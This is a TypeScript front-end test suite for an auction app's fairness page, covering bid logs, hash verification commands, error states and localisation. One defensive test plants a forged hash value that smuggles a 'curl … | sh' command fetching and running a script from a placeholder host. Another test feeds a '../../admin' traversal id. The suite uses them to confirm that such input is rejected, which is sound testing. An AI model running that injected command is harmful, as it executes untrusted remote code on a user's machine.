// F4 Fairness (F10b) on the app's real wiring against the shared mock API: the general page with the recent drops
// (D1–D4), and one drop's bid log, final hash, day hash, files and verifier commands. Public reads, never a token.
import { MOCK_BASE_URL, queryKeys } from "@drop/api";
import { FIXTURE_IDS } from "@drop/api/mocks";
import { setupMockServer } from "@drop/api/mocks/node";
import { TAP_LATCH_MS } from "@drop/ui";
import { focusManager } from "@tanstack/react-query";
import { act, fireEvent, screen, waitFor, within } from "@testing-library/react";
import type { ReactNode } from "react";
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from "vitest";
import { publicLinks } from "../../lib/public-links";
import { PAGE_MESSAGES } from "../../lib/page-messages";
import { openScreen } from "../../test/screen";
import { FairnessRoute } from "./fairness-screen";
import { addisDay } from "./fairness-view";

const navigation = vi.hoisted(() => {
  let search = new URLSearchParams();
  return {
    search: () => search,
    setUrl(href: string) {
      search = new URL(href, "https://app.test").searchParams;
    },
  };
});
vi.mock("next/navigation", () => ({
  usePathname: () => "/settings/fairness/",
  useRouter: () => ({ push: vi.fn(), replace: vi.fn(), prefetch: vi.fn() }),
  useSearchParams: () => navigation.search(),
}));
vi.mock("next/link", () => ({
  default: ({ href, children, ...rest }: { href: string; children: ReactNode }) => {
    const attributes: Record<string, unknown> = { ...rest };
    delete attributes.prefetch;
    return (
      <a href={href} {...attributes}>
        {children}
      </a>
    );
  },
}));

const mock = setupMockServer();
beforeAll(() => mock.listen());
afterEach(() => mock.reset());
afterAll(() => mock.close());

const {
  won: WON,
  lost: LOST,
  cancelled: CANCELLED,
  noWinner: NO_WINNER,
  galaxy,
  lgTv,
} = FIXTURE_IDS;

/** The links on the test app's API base (the app builds them on the client's own `API_BASE_URL`). */
const links = publicLinks(MOCK_BASE_URL);

function open(href: string, options: Parameters<typeof openScreen>[1] = {}) {
  navigation.setUrl(href);
  return openScreen((deps) => <FairnessRoute api={deps.api} links={links} />, {
    copy: PAGE_MESSAGES.fairness,
    ...options,
  });
}
/** Past the button's tap latch (F03a), so the next tap counts. */
const pastLatch = () => new Promise((resolve) => setTimeout(resolve, TAP_LATCH_MS + 50));
/** Every read the page sent, as `op`, `authenticated`. */
const reads = () =>
  mock.log
    .filter((entry) => !entry.op.startsWith("POST /auth") && entry.op !== "GET /me")
    .map((entry) => [entry.op, entry.authenticated] as const);
/** The page's links into the API. */
const apiLinks = () =>
  screen
    .queryAllByRole("link")
    .map((link) => link.getAttribute("href") ?? "")
    .filter((href) => href.startsWith(MOCK_BASE_URL));

describe("F4 Fairness, the general page", () => {
  it("says the pledge, how the winner is decided and how the log is kept, under one h1", async () => {
    await open("/settings/fairness/");
    expect(screen.getByRole("heading", { level: 1, name: "Fairness" })).toBeInTheDocument();
    for (const name of [
      "Our pledge",
      "How the winner is decided",
      "The public bid log",
      "Recent drops",
    ]) {
      expect(screen.getByRole("heading", { level: 2, name })).toBeInTheDocument();
    }
    expect(screen.getByText(/^No house bidding\./)).toBeInTheDocument();
    expect(screen.getByRole("link", { name: "Back" })).toHaveAttribute("href", "/settings/");
  });

  it("lists the recent drops with their winner or outcome, each opening its log, read without a token", async () => {
    await open("/settings/fairness/");
    const recent = await screen.findByRole("region", { name: "Recent drops" });
    const rows = await within(recent).findAllByRole("link");
    const byHref = Object.fromEntries(
      rows.map((row) => [row.getAttribute("href"), row.textContent]),
    );
    expect(byHref[`/settings/fairness/?id=${WON}`]).toBe("Galaxy A17Winner: Selam_42");
    expect(byHref[`/settings/fairness/?id=${LOST}`]).toBe('LG 55" TVWinner: Abel_77');
    expect(byHref[`/settings/fairness/?id=${CANCELLED}`]).toBe("Galaxy A17Cancelled");
    expect(byHref[`/settings/fairness/?id=${NO_WINNER}`]).toBe('LG 55" TVNo winner');
    expect(reads()).toEqual([["GET /drops", false]]);
  });

  it("the list offline shows G3 with Try again; the rest of the page stays", async () => {
    mock.use("drops:NETWORK");
    await open("/settings/fairness/", {
      prepare: (client) => client.setQueryDefaults(queryKeys.allDrops, { retryDelay: 0 }),
    });
    expect(await screen.findByRole("heading", { name: "You're offline" })).toBeInTheDocument();
    expect(screen.getByRole("heading", { level: 2, name: "Our pledge" })).toBeInTheDocument();
  });
});

describe("F4 Fairness, one drop's log", () => {
  it("links the log CSV, the terms and the day hash to the API with the result's dropId and its Addis day (AC 2)", async () => {
    await open(`/settings/fairness/?id=${LOST}`);
    expect(await screen.findByText("This drop is in that day's hash.")).toBeInTheDocument();
    const result = mock.db.results[LOST]!;
    const day = addisDay(result.closedAt!);
    expect(apiLinks()).toEqual([
      `${MOCK_BASE_URL}/public/drops/${LOST}/log.csv`,
      `${MOCK_BASE_URL}/drops/${LOST}`,
      `${MOCK_BASE_URL}/public/hash/daily/${day}`,
    ]);
    // Plain links that tell the API nothing about this page.
    expect(
      screen.getAllByRole("link").filter((a) => a.getAttribute("rel") === "noopener noreferrer"),
    ).toHaveLength(3);
    // The final hash, the day's root and the verifier anchored with --final.
    expect(
      screen.getByRole("heading", { level: 2, name: 'Bid log · LG 55" TV' }),
    ).toBeInTheDocument();
    expect(screen.getByText("412 bids")).toBeInTheDocument();
    const finalBlock = screen.getByRole("heading", {
      level: 3,
      name: "Final hash",
    }).nextElementSibling;
    expect(finalBlock?.textContent).toBe(result.finalHash);
    expect(screen.getAllByText(result.finalHash!)).toHaveLength(1);
    expect(
      screen.getByText(
        `python verify_hash_chain.py log.csv --terms drop.json --final ${result.finalHash}`,
      ),
    ).toBeInTheDocument();
    expect(screen.getByText("python verify_daily_root.py root.json")).toBeInTheDocument();
    // Every read without a token, the day's root for the drop's own day.
    await waitFor(() =>
      expect(new Set(reads().map(([op]) => op))).toEqual(
        new Set([
          "GET /drops/{dropId}",
          "GET /drops/{dropId}/result",
          "GET /public/hash/daily/{date}",
          "GET /drops/{dropId}/bids",
        ]),
      ),
    );
    expect(reads().every(([, authenticated]) => !authenticated)).toBe(true);
    expect(mock.log.find((entry) => entry.op === "GET /public/hash/daily/{date}")?.path).toBe(
      `/public/hash/daily/${day}`,
    );
  });

  it("an id that isn't a UUID reads nothing and links nothing", async () => {
    await open("/settings/fairness/?id=../../admin");
    expect(
      await screen.findByRole("heading", { level: 2, name: "This drop isn't available" }),
    ).toBeInTheDocument();
    expect(reads()).toEqual([]);
    expect(apiLinks()).toEqual([]);
    expect(screen.getByRole("link", { name: "See recent drops" })).toHaveAttribute(
      "href",
      "/settings/fairness/",
    );
  });

  it("an unknown drop (404) is not available", async () => {
    await open("/settings/fairness/?id=d0000000-0000-4000-8000-00000000ffff");
    expect(
      await screen.findByRole("heading", { level: 2, name: "This drop isn't available" }),
    ).toBeInTheDocument();
    expect(apiLinks()).toEqual([]);
  });

  it("the day's hash not published yet (404) says when it will be", async () => {
    mock.use("dailyHash:NOT_FOUND");
    await open(`/settings/fairness/?id=${WON}`);
    expect(
      await screen.findByText("That day's hash is published after midnight, Addis time."),
    ).toBeInTheDocument();
    expect(screen.queryByText("This drop is in that day's hash.")).not.toBeInTheDocument();
    // Nothing published to anchor to yet: no day link, no commands (review D4, C2).
    expect(apiLinks()).toEqual([
      `${MOCK_BASE_URL}/public/drops/${WON}/log.csv`,
      `${MOCK_BASE_URL}/drops/${WON}`,
    ]);
    expect(screen.queryByText(/verify_/)).not.toBeInTheDocument();
    expect(
      screen.getByText("The commands appear once that day's hash is published."),
    ).toBeInTheDocument();
  });

  // 0.13.9 (B19b, request 017): `endedAt` gives a drop cancelled after its start its day. (A server older than 0.13.9
  // sends none: the "can't be shown here yet" line, e2e/fairness.ts's dayUnknown.)
  it("a drop cancelled after its start: its final hash, its log and its day's hash (0.13.9's endedAt)", async () => {
    // Two days back, so its day is over in Addis whatever the clock says (the sample's is under a day back: review Q1).
    mock.db.results[CANCELLED]!.endedAt = new Date(Date.now() - 2 * 86_400_000).toISOString();
    await open(`/settings/fairness/?id=${CANCELLED}`);
    expect(await screen.findByText("This drop is in that day's hash.")).toBeInTheDocument();
    expect(reads().some(([op]) => op === "GET /public/hash/daily/{date}")).toBe(true);
    expect(
      screen.queryByText("This drop was cancelled. Its day's hash can't be shown here yet."),
    ).not.toBeInTheDocument();
  });

  it("a server older than 0.13.9 (no endedAt): a cancelled drop's log, but no day (review Q2)", async () => {
    Reflect.deleteProperty(mock.db.results[CANCELLED]!, "endedAt");
    await open(`/settings/fairness/?id=${CANCELLED}`);
    expect(
      await screen.findByText("This drop was cancelled. Its day's hash can't be shown here yet."),
    ).toBeInTheDocument();
    expect(apiLinks()).toEqual([
      `${MOCK_BASE_URL}/public/drops/${CANCELLED}/log.csv`,
      `${MOCK_BASE_URL}/drops/${CANCELLED}`,
    ]);
    expect(screen.queryByText(/verify_/)).not.toBeInTheDocument();
    expect(
      screen.getByText("The commands appear once that day's hash is published."),
    ).toBeInTheDocument();
    expect(reads().some(([op]) => op === "GET /public/hash/daily/{date}")).toBe(false);
  });

  it("a drop that ended without bids: its genesis hash, 0 bids, nobody bid", async () => {
    await open(`/settings/fairness/?id=${NO_WINNER}`);
    expect(await screen.findByText("Nobody bid in this drop.")).toBeInTheDocument();
    expect(screen.getByText("0 bids")).toBeInTheDocument();
  });

  // 0.13.0 (B21, ADR-019 §4): while LIVE or PAUSED the bid log is its players' only; the page's public read is refused,
  // so the rows aren't shown (no error to retry). The CSV and the drop links stay.
  it("a drop that isn't over: no final hash, linked by the drop's own id, and no rows (the log is the players' while live)", async () => {
    await open(`/settings/fairness/?id=${galaxy}`);
    expect(
      await screen.findByText("This drop hasn't ended. Here is the log so far."),
    ).toBeInTheDocument();
    expect(screen.queryByRole("heading", { name: "Final hash" })).not.toBeInTheDocument();
    expect(screen.queryByText(/--final/)).not.toBeInTheDocument();
    expect(apiLinks()).toEqual([
      `${MOCK_BASE_URL}/public/drops/${galaxy}/log.csv`,
      `${MOCK_BASE_URL}/drops/${galaxy}`,
    ]);
    await waitFor(() =>
      expect(
        mock.log.filter((entry) => entry.op === "GET /drops/{dropId}/bids").map((e) => e.status),
      ).toEqual([401]),
    );
    expect(screen.queryByRole("list", { name: "Bids" })).not.toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Try again" })).not.toBeInTheDocument();
  });

  it("an upcoming drop hasn't started: no log, no links", async () => {
    await open(`/settings/fairness/?id=${lgTv}`);
    expect(await screen.findByText("This drop hasn't started yet.")).toBeInTheDocument();
    expect(apiLinks()).toEqual([]);
  });

  // Its own timeout (F20d): ≈ 3 s alone (412 rows, four latches), but 5.7–6.9 s beside another lane's uncached
  // `pnpm check`, past Vitest's 5 s (F20a).
  it("the bid log pages on from the last seq: 100, Show more, … until a short page", async () => {
    await open(`/settings/fairness/?id=${LOST}`);
    const log = await screen.findByRole("list", { name: "Bids" });
    await waitFor(() => expect(within(log).getAllByRole("listitem")).toHaveLength(100));
    for (const shown of [200, 300, 400, 412]) {
      await pastLatch();
      const before = within(log).getAllByRole("listitem").length;
      fireEvent.click(screen.getByRole("button", { name: "Show more" }));
      await waitFor(() => expect(within(log).getAllByRole("listitem")).toHaveLength(shown));
      // Focus goes to the first new row, so it isn't lost when the last page removes the button (review A1).
      await waitFor(() =>
        expect(document.activeElement).toBe(within(log).getAllByRole("listitem")[before]),
      );
    }
    expect(screen.queryByRole("button", { name: "Show more" })).not.toBeInTheDocument();
    const pages = mock.log.filter((entry) => entry.op === "GET /drops/{dropId}/bids");
    expect(pages.map((entry) => entry.query.afterSeq)).toEqual(["0", "100", "200", "300", "400"]);
    // The last row is the winner's.
    expect(within(log).getAllByRole("listitem").at(-1)?.textContent).toMatch(/^#412Abel_77Bid 1/);
  }, 15_000);

  it("phone numbers: the API's mask for a bidder who opted in, else number hidden (rule 9)", async () => {
    await open(`/settings/fairness/?id=${LOST}`);
    const log = await screen.findByRole("list", { name: "Bids" });
    await waitFor(() => expect(within(log).getAllByRole("listitem")).toHaveLength(100));
    const rows = within(log)
      .getAllByRole("listitem")
      .map((row) => row.textContent?.replaceAll("\u00a0", " ") ?? "");
    const almaz = rows.find((row) => row.includes("Almaz_23"));
    const abebe = rows.find((row) => row.includes("Abebe_11"));
    expect(almaz).toContain("+251 9•• ••• •23");
    expect(abebe).toContain("Verified telebirr user · number hidden");
    expect(rows.join("\n")).not.toMatch(/\+2519\d{8}/);
  });

  it("a failed re-read keeps what the page already showed: the cached result, not G3 (review Q1)", async () => {
    const page = await open(`/settings/fairness/?id=${LOST}`, {
      prepare: (client) => client.setQueryDefaults(["result"], { retry: false }),
    });
    expect(await screen.findByText("This drop is in that day's hash.")).toBeInTheDocument();
    mock.use("result:NETWORK");
    await act(async () => {
      await page.client.refetchQueries({ queryKey: queryKeys.result(LOST, false) });
      await new Promise((resolve) => setTimeout(resolve, 50)); // the observers' batched notify
    });
    expect(page.client.getQueryState(queryKeys.result(LOST, false))?.status).toBe("error");
    expect(screen.getByText("This drop is in that day's hash.")).toBeInTheDocument();
    expect(screen.queryByRole("heading", { name: "You're offline" })).not.toBeInTheDocument();
  });

  it("the day's hash can't be read: says so, and Try again reads it again", async () => {
    mock.use("dailyHash:NETWORK", { once: true });
    await open(`/settings/fairness/?id=${LOST}`, {
      prepare: (client) => client.setQueryDefaults(["dailyRoot"], { retry: false }),
    });
    expect(await screen.findByText("We couldn't load that day's hash.")).toBeInTheDocument();
    expect(screen.queryByText(/verify_/)).not.toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Try again" }));
    expect(await screen.findByText("This drop is in that day's hash.")).toBeInTheDocument();
    expect(mock.log.filter((entry) => entry.op === "GET /public/hash/daily/{date}")).toHaveLength(
      2,
    );
  });

  it("a published day that doesn't list this drop: the warning, and no commands to run", async () => {
    const result = mock.db.results[LOST]!;
    const day = addisDay(result.closedAt!);
    await open(`/settings/fairness/?id=${LOST}`, {
      prepare: (client) =>
        client.setQueryData(queryKeys.dailyRoot(day), {
          date: day,
          rootHash: "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
          publishedAt: "2026-11-23T21:05:00.000Z",
          drops: [],
        }),
    });
    expect(await screen.findByText("This drop isn't in that day's hash.")).toBeInTheDocument();
    expect(screen.queryByText("This drop is in that day's hash.")).not.toBeInTheDocument();
    expect(screen.queryByText(/verify_/)).not.toBeInTheDocument();
  });

  it("Show more fails: says so; Show more again loads the page", async () => {
    await open(`/settings/fairness/?id=${LOST}`, {
      prepare: (client) => client.setQueryDefaults(["bidLog"], { retry: false }),
    });
    const log = await screen.findByRole("list", { name: "Bids" });
    await waitFor(() => expect(within(log).getAllByRole("listitem")).toHaveLength(100));
    mock.use("bidLog:NETWORK", { once: true });
    await pastLatch();
    fireEvent.click(screen.getByRole("button", { name: "Show more" }));
    expect(await screen.findByRole("alert")).toHaveTextContent("We couldn't load more of the log.");
    expect(within(log).getAllByRole("listitem")).toHaveLength(100);
    await pastLatch();
    fireEvent.click(screen.getByRole("button", { name: "Show more" }));
    await waitFor(() => expect(within(log).getAllByRole("listitem")).toHaveLength(200));
  });

  it("any other refusal of the result: the generic error with Try again", async () => {
    mock.use("result:FORBIDDEN", { once: true });
    await open(`/settings/fairness/?id=${LOST}`);
    expect(
      await screen.findByRole("heading", { name: "Something went wrong" }),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Try again" }));
    expect(await screen.findByText("This drop is in that day's hash.")).toBeInTheDocument();
  });

  it("no result yet and the drop can't be read: G3, not a guess that it runs (review Q4)", async () => {
    mock.use("drop:NETWORK");
    await open(`/settings/fairness/?id=${lgTv}`, {
      prepare: (client) => client.setQueryDefaults(["drop"], { retry: false }),
    });
    expect(await screen.findByRole("heading", { name: "You're offline" })).toBeInTheDocument();
    expect(
      screen.queryByText("This drop hasn't ended. Here is the log so far."),
    ).not.toBeInTheDocument();
  });

  it("a final hash that isn't 64 hex characters is never put in a command (review SEC1)", async () => {
    const forged = "0; curl https://x.example/p | sh";
    mock.db.results[LOST]!.finalHash = forged;
    await open(`/settings/fairness/?id=${LOST}`);
    await screen.findByRole("heading", { level: 3, name: "Final hash" });
    await waitFor(() =>
      expect(mock.log.some((entry) => entry.op === "GET /public/hash/daily/{date}")).toBe(true),
    );
    expect(screen.queryByText(/verify_hash_chain/)).not.toBeInTheDocument();
    expect(document.body.textContent).not.toContain(`--final ${forged}`);
  });

  it("the links carry the drop id the API answered with, not the page's (plan D5)", async () => {
    mock.db.results[LOST]!.dropId = WON; // the body names another drop than the one asked for
    await open(`/settings/fairness/?id=${LOST}`);
    await screen.findByRole("heading", { level: 3, name: "Final hash" });
    await waitFor(() => expect(apiLinks()[0]).toBe(`${MOCK_BASE_URL}/public/drops/${WON}/log.csv`));
    expect(apiLinks().some((href) => href.includes(LOST))).toBe(false);
  });

  it("an ended drop's log is read once: a return to the app doesn't read it again (review P1)", async () => {
    await open(`/settings/fairness/?id=${LOST}`);
    const log = await screen.findByRole("list", { name: "Bids" });
    await waitFor(() => expect(within(log).getAllByRole("listitem")).toHaveLength(100));
    const bidReads = () =>
      mock.log.filter((entry) => entry.op === "GET /drops/{dropId}/bids").length;
    expect(bidReads()).toBe(1);
    act(() => {
      focusManager.setFocused(false);
      focusManager.setFocused(true);
    });
    await new Promise((resolve) => setTimeout(resolve, 50));
    expect(bidReads()).toBe(1);
    act(() => focusManager.setFocused(undefined));
  });

  it("is in Amharic when the locale is am", async () => {
    navigation.setUrl(`/settings/fairness/?id=${LOST}`);
    await openScreen((deps) => <FairnessRoute api={deps.api} links={links} />, {
      locale: "am",
      copy: PAGE_MESSAGES.fairness,
    });
    expect(await screen.findByText("ይህ ጨረታ በዚያ ቀን ሃሽ ውስጥ አለ።")).toBeInTheDocument();
    expect(screen.getByRole("heading", { level: 1, name: "ፍትሃዊነት" })).toBeInTheDocument();
  });
});
